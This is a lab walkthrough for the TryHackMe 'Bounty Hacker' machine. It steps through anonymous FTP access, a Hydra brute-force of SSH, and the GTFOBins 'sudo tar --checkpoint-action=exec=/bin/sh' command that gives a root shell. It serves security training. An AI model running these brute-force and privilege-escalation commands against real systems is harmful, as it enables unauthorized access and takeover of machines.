# TryHackMe: Bounty Hacker — Walkthrough

# TryHackMe: Bounty Hacker — Walkthrough

**Difficulty:** Easy
**Category:** FTP Anonymous Login, Hydra Brute-Force, GTFOBins Privilege Escalation

---

## Step 1: Nmap Scan

Run a full port scan against the target to identify open services.

```bash
nmap -sC -sV -p- <target-ip>
```

**Results:**

- Port 21 — FTP
- Port 22 — SSH
- Port 80 — HTTP

---

## Step 2: Web Enumeration

Browse the site on port 80 to look for usernames or other clues:

```bash
http://<target-ip>
```

The site reveals a username to work with.

---

## Step 3: FTP Anonymous Login

Check if FTP allows anonymous access:

```bash
ftp <target-ip>
```

Login with:

```
Username: anonymous
Password: (blank or anonymous)
```

Anonymous login succeeds. Listing the directory shows files available for download:

```bash
ls
get <file1>
get <file2>
```

One of the downloaded files is a **password wordlist**.

---

## Step 4: Brute-Forcing SSH with Hydra

With a username (from the website) and a password wordlist (from FTP), brute-force SSH login using Hydra:

```bash
hydra -L userlist.txt -P wordlist.txt ssh://<target-ip>
```

Hydra returns a valid username/password combination.

---

## Step 5: SSH Login

Log in with the cracked credentials:

```bash
ssh <username>@<target-ip>
```

Grab the first flag:

```bash
cat user.txt
```

---

## Step 6: Privilege Escalation Enumeration

Check for sudo permissions:

```bash
sudo -l
```

**Finding:** The user can run `tar` as root without a password.

---

## Step 7: Exploiting `sudo tar` via GTFOBins

Checking [GTFOBins](https://gtfobins.github.io/gtfobins/tar/) for `tar` under the `sudo` entry gives the escalation command:

```bash
sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
```

This spawns a root shell.

---

## Step 8: Root Flag

Read the final flag as root:

```bash
cat /root/root.txt
```